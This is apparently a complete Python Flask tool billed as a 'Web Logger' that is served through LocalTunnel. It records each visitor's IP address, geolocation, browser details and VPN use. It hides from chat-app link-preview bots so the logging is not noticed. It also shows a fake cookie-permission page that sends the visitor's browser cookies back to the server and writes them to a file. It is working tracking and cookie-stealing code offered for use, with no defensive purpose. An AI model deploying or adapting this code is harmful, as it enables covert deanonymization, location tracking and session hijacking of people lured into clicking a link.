from flask import Flask, request, redirect, render_template_string
import requests
from datetime import datetime
import subprocess
import threading
import time
from colorama import Fore, Style, init

init(autoreset=True)

app = Flask(__name__)

subdomain_input = input(Fore.CYAN + "Which subdomain do you want to open this project in? " + Style.RESET_ALL)
port_input = int(input(Fore.CYAN + "Which port do you want to open this project in? " + Style.RESET_ALL))
redirect_url_input = input(Fore.CYAN + "Enter the URL you want users to link after visiting: " + Style.RESET_ALL)

bot_list = ["Discordbot", "Slackbot", "TelegramBot"]

def print_banner():
    print(Fore.GREEN + Style.BRIGHT + r"""
    ██╗  ██╗ ██████╗  ██████╗ 
    ╚██╗██╔╝     ██║  ██╔══██╗
     ╚███╔╝      ██║  ██████╔╝
     ██╔██╗ ██╗  ██║  ██╔══██╗
    ██╔╝ ██╗ ╚█████╔╝ ██║  ██║
    ╚═╝  ╚═╝  ╚════╝  ╚═╝  ╚═╝
    -- Web Logger v1.0 LocalTunnel Version -- (Cookie Enabled + Bot Filtered)
    """ + Style.RESET_ALL)
    print(Fore.YELLOW + "[*] Flask server starting..." + Style.RESET_ALL)
    print(Fore.YELLOW + "[*] LocalTunnel initializing..." + Style.RESET_ALL)

@app.route('/')
def main():
    print(Fore.MAGENTA + "[CLICK] Someone clicked the main link!" + Style.RESET_ALL)
    return redirect("/resim")

@app.route('/resim')
def log_ip():
    ip = request.headers.get('X-Forwarded-For', request.remote_addr)
    user_agent = request.headers.get('User-Agent')
    accept_lang = request.headers.get('Accept-Language', "Unknown")
    referer = request.headers.get('Referer', "Unknown")

    if any(bot in user_agent for bot in bot_list):
        print(Fore.RED + f"[BOT DETECTED] {user_agent} detected, didn't append to log!" + Style.RESET_ALL)
        return "OK"
    
    try:
        response = requests.get(f"https://ipinfo.io/{ip}/json")
        ip_data = response.json()
        ip_data.pop("readme", None)
    except Exception as e:
        ip_data = {"error": str(e)}

    vpn_detected = False
    org = ip_data.get("org", "")
    hostname = ip_data.get("hostname", "")
    if "VPN" in org.upper() or "VPN" in hostname.upper() or "PROXY" in org.upper() or "PROXY" in hostname.upper():
        vpn_detected = True

    with open("log.txt", "a", encoding="utf-8") as f:
        f.write(f"--- IP: {ip} ---\n")
        f.write(f"\tTimestamp: {datetime.now().isoformat()}\n")
        f.write(f"\tUser-Agent: {user_agent}\n")
        f.write(f"\tAccept-Language: {accept_lang}\n")
        f.write(f"\tReferer: {referer}\n")
        f.write(f"\tVPN/Proxy Detected: {vpn_detected}\n")
        for key, value in ip_data.items():
            f.write(f"\t{key}: {value}\n")
        f.write("\n")

    print(Fore.GREEN + f"[LOG] {ip} visited." + Style.RESET_ALL)
    print(Fore.RED + f"Data Saved!!!" + Style.RESET_ALL)

    html_content = f"""
    <html>
    <head>
        <title>Web Direction</title>
        <style>
            body {{ font-family: Arial, sans-serif; text-align:center; margin-top:100px; }}
            button {{
                padding: 15px 30px; 
                font-size: 18px; 
                border:none; 
                border-radius:8px; 
                cursor:pointer; 
                transition:0.3s;
            }}
            #cookie-btn {{ background-color:#4CAF50; color:white; }}
            #link-btn {{ background-color:#008CBA; color:white; display:none; margin-top:20px; }}
            button:hover {{ opacity:0.8; }}
        </style>
    </head>
    <body>
        <h2>We need your permission to enable cookies for testing.</h2>
        <button id="cookie-btn" onclick="allowCookies()">Allow Cookies</button>
        <br>
        <a id="link-btn" href="{redirect_url_input}" target="_blank">
            <button>Open Link</button>
        </a>

        <script>
            function allowCookies() {{
                const data = {{
                    viewport_width: window.innerWidth,
                    viewport_height: window.innerHeight,
                    platform: navigator.platform,
                    cookie_enabled: navigator.cookieEnabled,
                    cookies: document.cookie
                }};
                fetch('/extra', {{
                    method:'POST',
                    headers:{{'Content-Type':'application/json'}},
                    body: JSON.stringify(data)
                }});
                document.getElementById('cookie-btn').style.display='none';
                document.getElementById('link-btn').style.display='inline-block';
                alert('Cookies enabled! You can now open the link.');
            }}
        </script>
    </body>
    </html>
    """
    return html_content

@app.route('/extra', methods=['POST'])
def extra_info():
    data = request.get_json()
    ip = request.headers.get('X-Forwarded-For', request.remote_addr)
    with open("log.txt", "a", encoding="utf-8") as f:
        f.write(f"\t--- Browser/Device/Cookies Info ---\n")
        for k, v in data.items():
            f.write(f"\t{k}: {v}\n")
        f.write("\n")
    print(Fore.CYAN + f"[BROWSER DATA] {ip} additional info saved!" + Style.RESET_ALL)
    
    with open("cookies.txt", "a", encoding="utf-8") as f:
        f.write(f"--- {datetime.now().isoformat()} --- IP: {ip}\n")
        f.write(data.get("cookies","") + "\n\n")
    return "OK"

def start_localtunnel(port=port_input, subdomain=None):
    cmd = ["C:/Users/90535/AppData/Roaming/npm/lt.cmd", "--port", str(port)]
    if subdomain:
        cmd += ["--subdomain", subdomain]
    process = subprocess.Popen(cmd, stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True)
    for line in process.stdout:
        line = line.strip()
        if "https://" in line:
            print(Fore.CYAN + "[TUNNEL] " + line + Style.RESET_ALL)
        else:
            print(Fore.YELLOW + line + Style.RESET_ALL)

if __name__ == '__main__':
    print_banner()
    tunnel_thread = threading.Thread(target=start_localtunnel, args=(port_input, subdomain_input), daemon=True)
    tunnel_thread.start()
    time.sleep(2)
    app.run(port=port_input)
